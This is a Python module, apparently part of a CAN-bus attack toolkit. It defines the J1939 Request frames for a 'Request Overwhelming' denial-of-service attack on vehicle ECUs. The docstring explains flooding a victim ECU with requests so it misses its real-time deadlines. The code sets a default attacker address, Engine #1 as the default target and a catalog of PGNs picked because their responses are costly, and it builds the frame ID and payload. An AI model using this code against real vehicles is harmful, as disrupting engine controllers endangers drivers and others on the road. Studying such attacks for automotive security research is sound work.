"""J1939 request definitions for the Request Overwhelming attack (Availability).

Request Overwhelming floods a victim ECU with J1939 *Request* frames. Each request is
cheap to send but forces the victim to build and transmit a (more expensive) response
PGN. By repeating the request as fast as possible, the attacker keeps the victim busy
answering requests, computationally overwhelming it so it misses the real-time
deadlines of its main function. It exploits request-response protocols such as SAE
J1939 (built on top of 29-bit extended CAN identifiers).

J1939 29-bit identifier layout (MSB -> LSB):

    bits 28..26  Priority        (3 bits)
    bit  25      Reserved        (0)
    bit  24      Data Page       (0 for the Request PGN)
    bits 23..16  PDU Format (PF)  -> 0xEA for the Request PGN (59904)
    bits 15..8   PDU Specific     -> destination address (the victim ECU)
    bits 7..0    Source Address   -> the attacker's address

The Request PGN (59904 / 0xEA00) is PDU1 (PF = 0xEA < 240), so the PDU Specific byte
carries the destination address. The 3-byte data field carries the PGN the victim is
being asked to broadcast, little-endian.
"""

# Request PGN (59904 / 0xEA00): PDU Format byte used to build a J1939 Request frame.
REQUEST_PF = 0xEA

# J1939 defaults.
DEFAULT_PRIORITY = 6        # standard priority for a Request
DEFAULT_SOURCE_ADDRESS = 0xFA  # attacker address (0xFA = common off-board/service tool)
DEFAULT_DEST_ADDRESS = 0x00    # victim address (0x00 = Engine #1, a typical target)

# Catalog of PGNs an attacker commonly requests. The response to any of these is a
# multi-byte broadcast the victim must assemble, which is what makes the flood costly.
REQUESTABLE_PGNS = {
    "engine_temperature": 0xFEEE,  # 65262 — ET1 (coolant / oil temperature)
    "engine_speed":       0xF004,  # 61444 — EEC1 (engine speed / torque)
    "vehicle_speed":      0xFEF1,  # 65265 — CCVS (wheel-based vehicle speed)
    "fuel_economy":       0xFEF2,  # 65266 — LFE (fuel rate / economy)
    "engine_hours":       0xFEE5,  # 65253 — HOURS (total engine hours)
    "component_id":       0xFEEB,  # 65259 — CI (make / model / serial)
}


def build_request_id(priority: int, dest_addr: int, source_addr: int) -> int:
    """Build the 29-bit extended CAN identifier of a J1939 Request frame."""
    return (
        (priority & 0x7) << 26
        | REQUEST_PF << 16
        | (dest_addr & 0xFF) << 8
        | (source_addr & 0xFF)
    )


def build_request_payload(requested_pgn: int) -> list:
    """Build the 3-byte Request data field carrying the requested PGN (little-endian)."""
    return [
        requested_pgn & 0xFF,
        (requested_pgn >> 8) & 0xFF,
        (requested_pgn >> 16) & 0xFF,
    ]


def resolve_pgn(value) -> int:
    """Resolve a PGN from a catalog name or a numeric string ('65262', '0xFEEE')."""
    if isinstance(value, int):
        return value
    if value in REQUESTABLE_PGNS:
        return REQUESTABLE_PGNS[value]
    try:
        return int(value, 0)
    except (TypeError, ValueError):
        raise ValueError(
            f"Unknown PGN '{value}'. Use a catalog name "
            f"{sorted(REQUESTABLE_PGNS)} or a number (e.g. 65262 or 0xFEEE)."
        ) from None
